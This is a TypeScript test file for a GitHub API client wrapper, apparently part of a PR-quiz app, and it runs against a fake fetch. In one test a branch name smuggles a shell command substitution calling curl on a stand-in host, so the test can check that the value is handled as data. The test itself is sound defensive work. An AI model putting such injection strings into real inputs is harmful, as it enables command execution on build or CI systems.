// OctokitGitHub を、Octokit の下のフェイク fetch で確かめる（ネットワークに出ない）
import { describe, expect, it } from "vitest";
import { OctokitGitHub } from "../../src/github/client.js";
import { MemoryLogger } from "../fakes/fake-github.js";

const TOKEN = "ghs_test_token_not_real";

interface Req { method: string; url: URL; headers: Record<string, string>; body: unknown }
type Handler = (req: Req) => { status: number; body?: unknown; text?: string; headers?: Record<string, string> } | undefined;

function makeClient(handler: Handler) {
  const reqs: Req[] = [];
  const fetchImpl = (async (input: string | URL | Request, init?: RequestInit) => {
    const url = new URL(typeof input === "string" ? input : input instanceof URL ? input.href : input.url);
    const headers: Record<string, string> = {};
    new Headers(init?.headers).forEach((v, k) => (headers[k] = v));
    const body = typeof init?.body === "string" && init.body !== "" ? JSON.parse(init.body) : undefined;
    const req = { method: init?.method ?? "GET", url, headers, body };
    reqs.push(req);
    const r = handler(req) ?? { status: 404, body: { message: "Not Found" } };
    const text = r.text ?? JSON.stringify(r.body ?? {});
    return new Response(r.status === 204 ? null : text, {
      status: r.status,
      headers: { "content-type": r.text !== undefined ? "text/plain" : "application/json", ...(r.headers ?? {}) },
    });
  }) as typeof fetch;
  const logger = new MemoryLogger();
  const c = new OctokitGitHub({ token: TOKEN, repo: "alice/sample", statusContext: "pr-quiz", fetch: fetchImpl, logger });
  return { c, reqs, logger };
}

const PULL = {
  number: 12,
  state: "open",
  draft: false,
  user: { login: "alice", type: "User" },
  head: { sha: "a".repeat(40), ref: "feat/cache", repo: { full_name: "alice/sample" } },
  base: { repo: { full_name: "alice/sample" } },
  title: "t",
  body: null,
  labels: [{ name: "quiz-skip" }, { name: "bug" }],
};

const COMMENT = (id: number, body: string) => ({
  id,
  node_id: `IC_${id}`,
  body,
  user: { login: "github-actions[bot]", type: "Bot" },
  author_association: "NONE",
  created_at: "2026-12-10T03:00:00Z",
  html_url: `https://github.com/alice/sample/pull/12#issuecomment-${id}`,
});

describe("OctokitGitHub", () => {
  it("getPull を PullInfo にする。トークンはヘッダにだけ載る", async () => {
    const { c, reqs } = makeClient((r) => (r.url.pathname === "/repos/alice/sample/pulls/12" ? { status: 200, body: PULL } : undefined));
    const p = await c.getPull(12);
    expect(p).toEqual({
      number: 12,
      state: "open",
      draft: false,
      authorLogin: "alice",
      headSha: "a".repeat(40),
      headRepo: "alice/sample",
      baseRepo: "alice/sample",
      title: "t",
      body: "",
      labels: ["quiz-skip", "bug"],
      headRef: "feat/cache",
    });
    expect(reqs[0]?.headers.authorization).toBe(`token ${TOKEN}`);
    expect(reqs[0]?.url.href).not.toContain(TOKEN);
  });

  it("getDiff: diff の media type。406 なら files API から組み立てる", async () => {
    const { c, reqs } = makeClient((r) => {
      if (r.url.pathname === "/repos/alice/sample/pulls/12") return { status: 406, body: { message: "too large" } };
      if (r.url.pathname === "/repos/alice/sample/pulls/12/files") {
        return {
          status: 200,
          body: [
            { filename: "src/a.ts", status: "modified", patch: "@@ -1 +1 @@\n-a\n+b" },
            { filename: "src/new.ts", status: "added", patch: "@@ -0,0 +1 @@\n+x" },
            { filename: "img.png", status: "modified" },
          ],
        };
      }
      return undefined;
    });
    const d = await c.getDiff(12);
    expect(reqs[0]?.headers.accept).toMatch(/application\/vnd\.github\.(v3\.)?diff/);
    expect(d).toContain("diff --git a/src/a.ts b/src/a.ts\n--- a/src/a.ts\n+++ b/src/a.ts\n@@ -1 +1 @@\n-a\n+b");
    expect(d).toContain("--- /dev/null\n+++ b/src/new.ts");
    expect(d).toContain("diff --git a/img.png b/img.png");
  });

  it("getDiff: ふつうは diff の本文をそのまま返す", async () => {
    const { c } = makeClient(() => ({ status: 200, text: "diff --git a/x b/x\n" }));
    expect(await c.getDiff(12)).toBe("diff --git a/x b/x\n");
  });

  it("listComments（ページング）と lastEditorLogin（GraphQL の editor）", async () => {
    const { c, reqs } = makeClient((r) => {
      if (r.url.pathname === "/repos/alice/sample/issues/12/comments") {
        if (r.url.searchParams.get("page") === "2") return { status: 200, body: [COMMENT(2, "b")] };
        return {
          status: 200,
          body: [COMMENT(1, "a")],
          headers: { link: '<https://api.github.com/repos/alice/sample/issues/12/comments?per_page=100&page=2>; rel="next"' },
        };
      }
      if (r.url.pathname === "/graphql") {
        expect(r.body).toMatchObject({ variables: { id: "IC_2" } });
        return { status: 200, body: { data: { node: { editor: { login: "bob" } } } } };
      }
      return undefined;
    });
    const list = await c.listComments(12);
    expect(list.map((x) => x.id)).toEqual([1, 2]);
    expect(list[0]).toMatchObject({ userLogin: "github-actions[bot]", userType: "Bot", htmlUrl: COMMENT(1, "").html_url });
    expect(await c.lastEditorLogin(2)).toBe("bob");
    expect(reqs.filter((r) => r.url.pathname === "/graphql")).toHaveLength(1);
  });

  it("lastEditorLogin: 編集されていない（editor null）・GraphQL が失敗 → null", async () => {
    let graphqlFails = false;
    const { c } = makeClient((r) => {
      if (r.url.pathname === "/repos/alice/sample/issues/comments/5") return { status: 200, body: COMMENT(5, "x") };
      if (r.url.pathname === "/graphql") {
        return graphqlFails ? { status: 403, body: { message: "Resource not accessible by integration" } } : { status: 200, body: { data: { node: { editor: null } } } };
      }
      return undefined;
    });
    expect(await c.lastEditorLogin(5)).toBeNull();
    graphqlFails = true;
    expect(await c.lastEditorLogin(5)).toBeNull();
  });

  it("setStatus: context は pr-quiz、description は statusPayload から", async () => {
    const { c, reqs } = makeClient((r) => (r.method === "POST" ? { status: 201, body: {} } : undefined));
    await c.setStatus("b".repeat(40), { state: "pending", reason: "awaiting_answer", questionCount: 3 }, "https://x/y");
    expect(reqs[0]?.url.pathname).toBe(`/repos/alice/sample/statuses/${"b".repeat(40)}`);
    expect(reqs[0]?.body).toEqual({ state: "pending", description: "クイズに回答してください（3問）", context: "pr-quiz", target_url: "https://x/y" });
  });

  it("getPermission: role_name を優先し、無ければ permission", async () => {
    let body: unknown = { permission: "write", role_name: "maintain" };
    const { c } = makeClient((r) => (r.url.pathname === "/repos/alice/sample/collaborators/carol/permission" ? { status: 200, body } : undefined));
    expect(await c.getPermission("carol")).toBe("maintain");
    body = { permission: "admin" };
    expect(await c.getPermission("carol")).toBe("admin");
    body = { permission: "weird" };
    expect(await c.getPermission("carol")).toBe("none");
  });

  it("listOpenPullsByHead: head=owner:branch を URL エンコードして送る（ブランチ名はデータとして扱う）", async () => {
    const { c, reqs } = makeClient((r) => (r.url.pathname === "/repos/alice/sample/pulls" ? { status: 200, body: [PULL] } : undefined));
    const branch = "$(curl evil.example)\nmain";
    const out = await c.listOpenPullsByHead({ headOwner: "mallory", headBranch: branch });
    expect(out).toHaveLength(1);
    expect(reqs[0]?.url.searchParams.get("head")).toBe(`mallory:${branch}`);
    expect(reqs[0]?.url.searchParams.get("state")).toBe("open");
  });

  it("listLabelEvents は labeled / unlabeled だけ", async () => {
    const { c } = makeClient(() => ({
      status: 200,
      body: [
        { event: "labeled", label: { name: "quiz-skip" }, actor: { login: "alice", type: "User" }, created_at: "2026-12-10T03:00:00Z" },
        { event: "commented", actor: { login: "alice", type: "User" }, created_at: "2026-12-10T03:00:01Z" },
        { event: "unlabeled", label: { name: "quiz-skip" }, actor: { login: "ci-app[bot]", type: "Bot" }, created_at: "2026-12-10T03:00:02Z" },
      ],
    }));
    expect(await c.listLabelEvents(12)).toEqual([
      { label: "quiz-skip", actor: "alice", actorType: "User", event: "labeled", createdAt: "2026-12-10T03:00:00Z" },
      { label: "quiz-skip", actor: "ci-app[bot]", actorType: "Bot", event: "unlabeled", createdAt: "2026-12-10T03:00:02Z" },
    ]);
  });

  it("createComment / updateComment / addReaction", async () => {
    const { c, reqs } = makeClient((r) => {
      if (r.method === "POST" && r.url.pathname === "/repos/alice/sample/issues/12/comments") return { status: 201, body: COMMENT(77, "x") };
      if (r.method === "PATCH") return { status: 200, body: COMMENT(77, "y") };
      if (r.method === "POST") return { status: 201, body: {} };
      return undefined;
    });
    expect(await c.createComment(12, "x")).toBe(77);
    await c.updateComment(77, "y");
    await c.addReaction(77, "eyes");
    expect(reqs.map((r) => `${r.method} ${r.url.pathname}`)).toEqual([
      "POST /repos/alice/sample/issues/12/comments",
      "PATCH /repos/alice/sample/issues/comments/77",
      "POST /repos/alice/sample/issues/comments/77/reactions",
    ]);
    expect(reqs[2]?.body).toEqual({ content: "eyes" });
  });
});
